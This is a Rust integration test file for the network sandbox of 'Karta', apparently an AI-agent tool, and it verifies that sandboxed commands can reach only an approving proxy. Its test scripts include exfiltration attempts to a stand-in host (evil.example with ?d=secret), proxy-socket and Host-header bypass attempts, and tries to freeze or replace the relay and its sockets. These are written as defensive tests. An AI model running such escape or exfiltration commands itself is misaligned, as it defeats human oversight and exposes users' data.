//! What a sandboxed command can reach: Karta's proxy, and nothing else.
#![cfg(target_os = "linux")]

use std::collections::BTreeMap;
use std::io::{Read, Write};
use std::os::unix::fs::symlink;
use std::path::PathBuf;
use std::process::Output;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use async_trait::async_trait;
use karta_core::Decision;
use karta_core::guard::{Action, Guard};
use karta_net::command::{Asked, Caller};
use karta_net::policy::{Policy, Sites};
use karta_tools::sandbox::{Network, Sandbox, detect_sandbox, find_ways_out, prepare, run};
use tokio::io::{AsyncReadExt, AsyncWriteExt};

/// Says yes to sites with this in their name, after a while.
struct Owner {
    yes: &'static str,
    after: Duration,
    questions: Mutex<Vec<String>>,
}

#[async_trait]
impl Guard for Owner {
    async fn check(&self, a: &Action) -> Decision {
        self.questions.lock().unwrap().push(a.summary.lines().next().unwrap().to_string());
        tokio::time::sleep(self.after).await;
        if a.summary.contains(self.yes) { Decision::Allow } else { Decision::Deny("denied by user".into()) }
    }
}

struct Trial {
    dir: tempfile::TempDir,
    workspace: PathBuf,
    sandbox: Arc<dyn Sandbox>,
    owner: Arc<Owner>,
    policy: Arc<Policy>,
}

fn detect(state: &std::path::Path, network: Network) -> Option<Arc<dyn Sandbox>> {
    let sandbox = detect_sandbox(state, &[], network);
    if !sandbox.isolated() {
        assert!(std::env::var_os("KARTA_REQUIRE_SANDBOX").is_none(), "bubblewrap must work here");
        return None;
    }
    Some(sandbox)
}

/// `None` where bubblewrap doesn't work and isn't required.
fn trial_with(yes: &'static str, after: Duration, sites: &str) -> Option<Trial> {
    let dir = tempfile::tempdir().unwrap();
    let base = dir.path().canonicalize().unwrap();
    let workspace = base.join("ws");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::write(base.join("sites.toml"), sites).unwrap();
    let network = Network::Approved { relay: env!("CARGO_BIN_EXE_karta").into() };
    let sandbox = detect(&base.join("state"), network)?;
    let owner = Arc::new(Owner { yes, after, questions: Mutex::default() });
    let policy = Policy::new(Sites::open(base.join("sites.toml")));
    Some(Trial { dir, workspace, sandbox, owner, policy })
}
fn trial() -> Option<Trial> {
    trial_with("nothing at all", Duration::ZERO, "")
}

impl Trial {
    fn asked(&self) -> Asked {
        let guard = self.owner.clone();
        let caller = Caller { guard, agent: "scout".into(), server: None, why: "testing".into() };
        Asked::new(self.policy.clone(), caller)
    }
    async fn sh_with(&self, script: &str, secs: u64, asked: Option<&Asked>) -> anyhow::Result<Output> {
        let (env, limit) = (BTreeMap::new(), Duration::from_secs(secs));
        run(self.sandbox.as_ref(), script, &self.workspace, &self.workspace, &env, limit, asked).await
    }
    async fn sh(&self, script: &str) -> Output {
        self.sh_with(script, 60, Some(&self.asked())).await.unwrap()
    }
    fn questions(&self) -> Vec<String> {
        self.owner.questions.lock().unwrap().clone()
    }
}

/// A server on this machine's localhost that counts who connects.
fn host_server() -> (u16, Arc<AtomicUsize>) {
    let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = l.local_addr().unwrap().port();
    let seen = Arc::new(AtomicUsize::new(0));
    let count = seen.clone();
    std::thread::spawn(move || {
        for mut c in l.incoming().flatten() {
            count.fetch_add(1, Ordering::SeqCst);
            let _ = c.read(&mut [0; 1024]);
            let _ = c.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 4\r\nConnection: close\r\n\r\nhost");
        }
    });
    (port, seen)
}

fn out(o: &Output) -> String {
    String::from_utf8_lossy(&o.stdout).into_owned()
}

/// curl's exit code for "couldn't connect", so a missing curl can't pass for a closed network.
const NO_CONNECTION: Option<i32> = Some(7);

#[tokio::test]
async fn a_listed_device_is_reached_through_karta() {
    let (port, seen) = host_server();
    let sites = format!("local = [\"127.0.0.1:{port}\"]");
    let Some(t) = trial_with("nothing", Duration::ZERO, &sites) else { return };
    // `--noproxy ''`: use the proxy even for localhost.
    let o = t.sh(&format!("curl -sS --noproxy '' http://127.0.0.1:{port}/")).await;
    assert_eq!((out(&o).as_str(), seen.load(Ordering::SeqCst)), ("host", 1), "{o:?}");
    assert!(t.questions().is_empty());
}

#[tokio::test]
async fn a_new_site_asks_and_is_named_when_blocked() {
    let Some(t) = trial() else { return };
    let asked = t.asked();
    let script = "for i in 1 2; do curl -sS -o /dev/null https://evil.example/?d=secret; done; curl -sS http://10.0.0.1/";
    let o = t.sh_with(script, 60, Some(&asked)).await.unwrap();
    assert!(out(&o).contains("blocked by Karta"), "{o:?}");
    assert_eq!(t.questions(), ["connect to evil.example"]);
    assert_eq!(
        asked.report(),
        ["blocked: 10.0.0.1 (a private address)", "blocked: evil.example (denied by user)"]
    );
}

/// The owner says yes, but the name leads to this machine.
#[tokio::test]
async fn a_public_name_for_a_private_address() {
    let (port, seen) = host_server();
    let Some(t) = trial_with("localhost", Duration::ZERO, "") else { return };
    let asked = t.asked();
    let script = format!("curl -sS --noproxy '' http://localhost:{port}/");
    t.sh_with(&script, 60, Some(&asked)).await.unwrap();
    assert_eq!((t.questions().len(), seen.load(Ordering::SeqCst)), (1, 0));
    assert!(asked.report()[0].contains("leads to a private address"), "{:?}", asked.report());
}

#[tokio::test]
async fn the_owners_time_is_not_the_commands() {
    let Some(t) = trial_with("nothing", Duration::from_secs(4), "") else { return };
    let script = "curl -sS -o /dev/null https://slow.example/; echo finished";
    assert_eq!(out(&t.sh_with(script, 2, Some(&t.asked())).await.unwrap()), "finished\n");
    let e = t.sh_with("sleep 9", 2, Some(&t.asked())).await.unwrap_err();
    assert!(e.to_string().contains("timed out"), "{e:#}");
}

// This and `no_dns` also pass on a machine without internet; `no_host_localhost`
// is the one that shows the difference to a shared network.
#[tokio::test]
async fn no_direct_connection() {
    let Some(t) = trial() else { return };
    let o = t.sh("curl -sS --noproxy '*' -m 5 http://1.1.1.1/").await;
    assert_eq!(o.status.code(), NO_CONNECTION, "{o:?}");
}

#[tokio::test]
async fn no_host_localhost() {
    let Some(mut t) = trial() else { return };
    let (port, seen) = host_server();
    let script = format!("curl -sS --noproxy '*' -m 5 http://127.0.0.1:{port}/");
    // With questions or, for diffs, without any way out.
    for asked in [Some(t.asked()), None] {
        let o = t.sh_with(&script, 30, asked.as_ref()).await.unwrap();
        assert_eq!(o.status.code(), NO_CONNECTION, "{o:?}");
    }
    assert_eq!(seen.load(Ordering::SeqCst), 0);
    // The same command with a shared network does get there, so the test can tell.
    t.sandbox = detect(&t.dir.path().join("open"), Network::Shared).unwrap();
    let o = t.sh(&script).await;
    assert_eq!(out(&o), "host", "{o:?}");
}

#[tokio::test]
async fn no_dns() {
    let Some(t) = trial() else { return };
    let o = t.sh("getent hosts example.com").await;
    assert_eq!(o.status.code(), Some(2), "{o:?}"); // 2: not found
}

#[tokio::test]
async fn talking_to_the_socket_directly_is_no_shortcut() {
    let Some(t) = trial() else { return };
    let o = t
        .sh("curl -sS --noproxy '*' --unix-socket /run/karta/sockets/out.sock http://evil.example/; \
             curl -sS --noproxy '' -x '' --unix-socket /run/karta/sockets/out.sock --request-target http://evil.example/ http://x/")
        .await;
    assert!(out(&o).contains("this is a proxy") && out(&o).contains("blocked by Karta"), "{o:?}");
    assert_eq!(t.questions(), ["connect to evil.example"]);
}

/// Karta listens there, so whoever replaces a socket could redirect Karta.
#[tokio::test]
async fn the_sockets_cannot_be_replaced() {
    let Some(t) = trial() else { return };
    let o = t
        .sh("cd /run/karta/sockets && ls && ! rm -f out.sock && ! ln -s /x in.sock && ! touch y && echo safe")
        .await;
    assert_eq!(out(&o), "out.sock\nsafe\n", "{o:?}");
}

#[tokio::test]
async fn keeps_stdin_stdout_and_code() {
    let Some(t) = trial() else { return };
    let (ws, env) = (&t.workspace, BTreeMap::new());
    let asked = t.asked();
    let mut job = prepare(t.sandbox.as_ref(), "cat; exit 7", ws, ws, &env, Some(&asked), None).await.unwrap();
    let mut child = job.command.stdin(std::process::Stdio::piped()).spawn().unwrap();
    child.stdin.take().unwrap().write_all(b"a\0b\n").await.unwrap();
    let o = tokio::time::timeout(Duration::from_secs(30), child.wait_with_output()).await.unwrap().unwrap();
    assert_eq!((o.stdout.as_slice(), o.status.code()), (b"a\0b\n".as_slice(), Some(7)), "{o:?}");
}

#[tokio::test]
async fn a_preview_is_reachable() {
    let Some(t) = trial() else { return };
    let port = std::net::TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port();
    let script = format!("sleep 1; exec python3 -m http.server {port} --bind 127.0.0.1");
    let (ws, env, asked) = (&t.workspace, BTreeMap::new(), t.asked());
    let mut job = prepare(t.sandbox.as_ref(), &script, ws, ws, &env, Some(&asked), Some(port)).await.unwrap();
    let _server = job.command.spawn().unwrap();
    let connection = job.connection.unwrap();
    // Karta's own port is open from the start; only this shows that the app is too.
    assert!(!connection.ready().await);
    let start = Instant::now();
    while !connection.ready().await {
        assert!(start.elapsed() < Duration::from_secs(20));
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    let mut c = tokio::net::TcpStream::connect(("127.0.0.1", port)).await.unwrap();
    c.write_all(b"GET / HTTP/1.0\r\n\r\n").await.unwrap();
    let mut answer = String::new();
    c.read_to_string(&mut answer).await.unwrap();
    assert!(answer.starts_with("HTTP/1.0 200"), "{answer}");
}

#[tokio::test]
async fn stopping_the_relay_gains_nothing() {
    let Some(mut t) = trial() else { return };
    let (port, seen) = host_server();
    // Killing the relay would end the sandbox before curl gets anywhere, so freeze it.
    let script = format!(
        "kill -STOP $PPID; curl -sS --noproxy '*' -m 5 http://127.0.0.1:{port}/; c=$?; kill -CONT $PPID; exit $c"
    );
    let o = t.sh(&script).await;
    assert_eq!(o.status.code(), NO_CONNECTION, "{o:?}");
    assert_eq!(seen.load(Ordering::SeqCst), 0);
    // There is no relay to freeze here, only bubblewrap itself; the connection works.
    t.sandbox = detect(&t.dir.path().join("open"), Network::Shared).unwrap();
    let o = t.sh(&script).await;
    assert_eq!(out(&o), "host", "{o:?}");
}

#[tokio::test]
async fn killing_the_relay_ends_the_command() {
    let Some(t) = trial() else { return };
    let o = t.sh("kill -9 $PPID; sleep 5; echo still here").await;
    assert_eq!((o.status.code(), out(&o).as_str()), (Some(128 + 9), ""), "{o:?}");
}

/// Without a working relay there is no sandbox, and so a question before every
/// command. Never a sandbox with the network open.
#[test]
fn a_broken_relay_means_no_sandbox() {
    let dir = tempfile::tempdir().unwrap();
    let broken = Network::Approved { relay: "/bin/false".into() };
    assert!(!detect_sandbox(dir.path(), &[], broken).isolated());
}

/// `karta doctor` runs next to the service and must leave its sockets alone.
#[test]
fn only_old_sockets_are_removed() {
    let Some(t) = trial() else { return };
    let net = t.dir.path().join("state/net");
    let (mine, old) = (net.join(std::process::id().to_string()), net.join("999999999"));
    std::fs::create_dir_all(mine.join("x")).unwrap();
    std::fs::create_dir_all(&old).unwrap();
    symlink("/", net.join("999999998")).unwrap(); // removed itself, not what it points to
    detect(&t.dir.path().join("state"), Network::Approved { relay: env!("CARGO_BIN_EXE_karta").into() })
        .unwrap();
    assert!(mine.join("x").exists() && !old.exists() && std::path::Path::new("/bin").exists());
}

/// For the tests below, which need the internet.
fn online() -> bool {
    std::env::var_os("KARTA_REQUIRE_SANDBOX").is_some()
}

/// Both sites are on one hosting network, which would answer for either.
#[tokio::test]
async fn an_approved_site_is_no_way_to_its_neighbours() {
    let Some(t) = trial().filter(|_| online()) else { return };
    let asked = t.asked();
    let ok = "curl -sS -o /dev/null https://registry.npmjs.org/is-odd";
    let o = t.sh_with(ok, 60, Some(&asked)).await.unwrap();
    assert!(o.status.success(), "{o:?}");
    for (script, why) in [
        (
            "curl -sS --connect-to example.com:443:registry.npmjs.org:443 https://example.com/",
            "asked for example.com instead",
        ),
        ("curl -sS -p -H 'Host: example.com' http://registry.npmjs.org/", "isn't encrypted"),
    ] {
        let o = t.sh_with(script, 60, Some(&asked)).await.unwrap();
        assert!(!o.status.success() && out(&o).is_empty(), "{o:?}");
        let report = asked.report();
        assert!(report.len() == 1 && report[0].contains(why), "{report:?}");
    }
    assert!(t.questions().is_empty());
}

#[tokio::test]
async fn a_yes_after_the_program_gave_up_counts_for_the_next() {
    let Some(t) = trial_with("example.com", Duration::from_secs(3), "").filter(|_| online()) else { return };
    let o = t.sh("curl -sS -m 1 https://example.com/").await;
    assert!(!o.status.success(), "{o:?}");
    tokio::time::sleep(Duration::from_secs(4)).await;
    let o = t.sh("curl -sS https://example.com/").await;
    assert!(out(&o).contains("Example Domain"), "{o:?}");
    assert_eq!(t.questions().len(), 1);
}

#[tokio::test]
async fn a_preview_can_be_restarted() {
    let Some(t) = trial() else { return };
    let port = std::net::TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port();
    let cfg = karta_core::config::GatewayConfig {
        public_host: Some("box.tail1.ts.net".into()),
        ..Default::default()
    };
    let previews = karta_gateway::PreviewManager::new(cfg, t.workspace.clone());
    let command = format!("exec python3 -m http.server {port} --bind 127.0.0.1");
    for _ in 0..3 {
        let sandbox = t.sandbox.as_ref();
        previews.start("app", "App", &command, &t.workspace, port, sandbox, &t.asked()).await.unwrap();
    }
    previews.stop_all().await;
}

struct NoSecrets;
#[async_trait]
impl karta_core::secret::SecretStore for NoSecrets {
    async fn resolve(&self, _: &str, _: &str) -> anyhow::Result<secrecy::SecretString> {
        anyhow::bail!("none")
    }
    async fn put(&self, _: &str, _: secrecy::SecretString, _: Vec<String>) -> anyhow::Result<()> {
        Ok(())
    }
    async fn list(&self) -> anyhow::Result<Vec<karta_core::secret::SecretMeta>> {
        Ok(vec![])
    }
    async fn remove(&self, _: &str) -> anyhow::Result<bool> {
        Ok(false)
    }
    async fn values_for_redaction(&self) -> Vec<secrecy::SecretString> {
        vec![]
    }
}

#[tokio::test]
async fn an_mcp_server_installs_and_starts() {
    let Some(t) = trial().filter(|_| online()) else { return };
    let hub = karta_mcp::McpHub::new(
        t.dir.path().join("mcp.toml"),
        t.workspace.clone(),
        t.sandbox.clone(),
        Arc::new(NoSecrets),
        t.policy.clone(),
    );
    hub.ask_through(t.owner.clone());
    let cfg = karta_mcp::ServerConfig {
        command: Some("npx".into()),
        args: vec!["-y".into(), "@modelcontextprotocol/server-everything".into()],
        ..Default::default()
    };
    hub.put_server("everything", cfg).await.unwrap();
    let tools = hub.tools("everything").await.unwrap();
    assert!(tools.iter().any(|t| t.0 == "echo"), "{tools:?}");
    assert_eq!(t.questions(), Vec::<String>::new());
}

#[tokio::test]
async fn installing_from_npm_asks_nothing() {
    let Some(t) = trial().filter(|_| online()) else { return };
    let o = t.sh("npm install --no-audit --no-fund --cache /tmp/npm is-odd 2>&1").await;
    assert!(o.status.success(), "{}", out(&o));
    assert!(t.workspace.join("node_modules/is-odd").exists());
    assert_eq!(t.questions(), Vec::<String>::new());
}

#[tokio::test]
async fn installing_from_pypi_asks_for_its_two_sites() {
    // Both names have "py" in them.
    let Some(t) = trial_with("py", Duration::ZERO, "").filter(|_| online()) else { return };
    let o = t.sh("python3 -m pip download --no-cache-dir --no-deps -d /tmp/pip six 2>&1").await;
    assert!(o.status.success(), "{}", out(&o));
    assert_eq!(t.questions(), ["connect to pypi.org", "connect to files.pythonhosted.org"]);
}

/// What `karta doctor` runs. It must also notice when something is wrong.
#[tokio::test]
async fn the_doctor_finds_ways_out() {
    let Some(t) = trial() else { return };
    let found = find_ways_out(t.sandbox.as_ref()).await.unwrap();
    assert!(found.is_empty(), "{found:?}");
    let shared = detect(&t.dir.path().join("shared"), Network::Shared).unwrap();
    let found = find_ways_out(shared.as_ref()).await.unwrap();
    assert!(found.contains(&"this machine".to_string()), "{found:?}");
    assert!(found.iter().any(|f| f.starts_with("the network (")), "{found:?}");
}
